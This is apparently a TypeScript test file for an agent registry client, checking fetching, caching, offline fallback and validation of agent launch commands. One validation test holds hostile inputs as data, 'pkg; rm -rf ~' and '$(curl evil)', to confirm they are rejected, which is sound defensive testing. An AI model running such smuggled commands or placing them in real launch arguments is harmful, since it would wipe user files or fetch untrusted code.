// The ACP registry: fetch, cache, offline and bad-data behaviour. No network: fetch is injected.
import { afterAll, expect, test } from "bun:test";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { AcpRegistry, commandFor, type RegistryFetch } from "./registry";

const dirs: string[] = [];
const fresh = () => { const d = mkdtempSync(join(tmpdir(), "belayd-reg-")); dirs.push(d); return join(d, "acp-registry.json"); };
afterAll(() => { for (const d of dirs) rmSync(d, { recursive: true, force: true }); });

const good = {
  version: "1.0.0",
  agents: [
    { id: "gemini", name: "Gemini CLI", version: "0.73.0", description: "Google", website: "https://x.dev", distribution: { npx: { package: "@google/gemini-cli@0.73.0", args: ["--acp"] } } },
    { id: "fast-agent", name: "fast-agent", version: "0.10", description: "py", distribution: { uvx: { package: "fast-agent-acp==0.10.66", args: ["-x"] } } },
    { id: "amp", name: "Amp", version: "1", description: "bin", distribution: { binary: { "darwin-aarch64": { archive: "https://example.com/a.tar.gz", cmd: "./amp" } } } },
  ],
  extensions: [],
};
const ok = (body: unknown): RegistryFetch => async () => ({ ok: true, status: 200, text: async () => (typeof body === "string" ? body : JSON.stringify(body)) });
const down: RegistryFetch = async () => { throw new Error("offline"); };
const counting = (inner: RegistryFetch) => { const f = Object.assign(async (u: string) => { f.calls++; return inner(u); }, { calls: 0 }); return f; };
const t0 = new Date("2026-12-12T10:00:00Z");

test("fetch ok: lists agents, writes the cache with a timestamp", async () => {
  const file = fresh();
  const r = await new AcpRegistry({ file, fetch: ok(good), now: () => t0 }).get();
  expect(r.state).toBe("ok");
  expect(r.agents.map((a) => a.id)).toEqual(["gemini", "fast-agent", "amp"]);
  expect(r.fetchedAt).toBe(t0.toISOString());
  expect(JSON.parse(readFileSync(file, "utf8")).fetchedAt).toBe(t0.toISOString());
});

test("command display: exact npx / uvx line, binary-only has none", async () => {
  const r = await new AcpRegistry({ file: fresh(), fetch: ok(good), now: () => t0 }).get();
  const by = Object.fromEntries(r.agents.map((a) => [a.id, a]));
  expect(by.gemini!.display).toBe("npx -y @google/gemini-cli@0.73.0 --acp");
  expect(by.gemini!.command).toEqual(["npx", "-y", "@google/gemini-cli@0.73.0", "--acp"]);
  expect(by["fast-agent"]!.display).toBe("uvx fast-agent-acp==0.10.66 -x");
  expect(by.amp!.runner).toBe("binary");
  expect(by.amp!.command).toBeNull();
  expect(by.amp!.display).toBeNull();
  expect(commandFor({ npx: { package: "p@1" } })).toEqual(["npx", "-y", "p@1"]);
});

test("cache hit: a fresh cache is used and the network is not touched", async () => {
  const file = fresh();
  await new AcpRegistry({ file, fetch: ok(good), now: () => t0 }).get();
  const f = counting(ok(good));
  const r = await new AcpRegistry({ file, fetch: f, now: () => new Date(t0.getTime() + 60_000), ttlMs: 3_600_000 }).get();
  expect(f.calls).toBe(0);
  expect(r.state).toBe("ok");
  expect(r.agents.length).toBe(3);
  // refresh forces the network
  await new AcpRegistry({ file, fetch: f, now: () => t0 }).get({ refresh: true });
  expect(f.calls).toBe(1);
});

test("offline with a cache: shows the stale list and says why", async () => {
  const file = fresh();
  await new AcpRegistry({ file, fetch: ok(good), now: () => t0 }).get();
  const r = await new AcpRegistry({ file, fetch: down, now: () => new Date(t0.getTime() + 99 * 3_600_000), ttlMs: 3_600_000 }).get();
  expect(r.state).toBe("stale");
  expect(r.agents.length).toBe(3);
  expect(r.fetchedAt).toBe(t0.toISOString());
  expect(r.why).toContain("offline");
});

test("offline without a cache: registry unavailable, nothing listed", async () => {
  const r = await new AcpRegistry({ file: fresh(), fetch: down, now: () => t0 }).get();
  expect(r.state).toBe("unavailable");
  expect(r.agents).toEqual([]);
  expect(r.why).toBeTruthy();
});

test("malformed JSON: not saved; stale cache kept, else unavailable", async () => {
  const file = fresh();
  const none = await new AcpRegistry({ file, fetch: ok("{not json"), now: () => t0 }).get();
  expect(none.state).toBe("unavailable");
  expect(existsSync(file)).toBe(false);
  await new AcpRegistry({ file, fetch: ok(good), now: () => t0 }).get();
  const later = () => new Date(t0.getTime() + 99 * 3_600_000);
  for (const bad of ["{not json", { version: "1", agents: "nope" }, { agents: [] }, { version: "1", agents: [{ id: "BAD ID", name: "x" }] }]) {
    const r = await new AcpRegistry({ file, fetch: ok(bad), now: later, ttlMs: 1000 }).get();
    expect(r.state).toBe("stale");
    expect(r.agents.length).toBe(3);
  }
  expect(JSON.parse(readFileSync(file, "utf8")).agents.length).toBe(3);
});

test("a bad HTTP status fails safely", async () => {
  const r = await new AcpRegistry({ file: fresh(), fetch: async () => ({ ok: false, status: 503, text: async () => "" }), now: () => t0 }).get();
  expect(r.state).toBe("unavailable");
});

test("every field is validated: shell characters and bad runners are dropped, good agents stay", async () => {
  const evil = { version: "1", agents: [
    good.agents[0],
    { id: "x1", name: "Evil", version: "1", description: "d", distribution: { npx: { package: "pkg; rm -rf ~" } } },
    { id: "x2", name: "Evil2", version: "1", description: "d", distribution: { npx: { package: "ok@1", args: ["$(curl evil)"] } } },
    { id: "x3", name: "Evil3", version: "1", description: "d", distribution: { npx: { package: "--yes" } } },
    { id: "x4", name: "Evil4", version: "1", description: "d", distribution: {} },
    { id: "x5", name: "Evil5", version: "1", description: "d", distribution: { binary: { "darwin-aarch64": { archive: "http://insecure/a.tgz", cmd: "x" } } } },
  ] };
  const r = await new AcpRegistry({ file: fresh(), fetch: ok(evil), now: () => t0 }).get();
  expect(r.state).toBe("ok");
  expect(r.agents.map((a) => a.id)).toEqual(["gemini"]);
});

test("a corrupt cache file is ignored", async () => {
  const file = fresh();
  writeFileSync(file, "garbage");
  const r = await new AcpRegistry({ file, fetch: down, now: () => t0 }).get();
  expect(r.state).toBe("unavailable");
});

test("nothing runs: the registry never spawns anything", async () => {
  // AcpRegistry takes no spawn dependency at all; fetching and listing are pure data.
  const r = new AcpRegistry({ file: fresh(), fetch: ok(good), now: () => t0 });
  expect("spawn" in r).toBe(false);
});
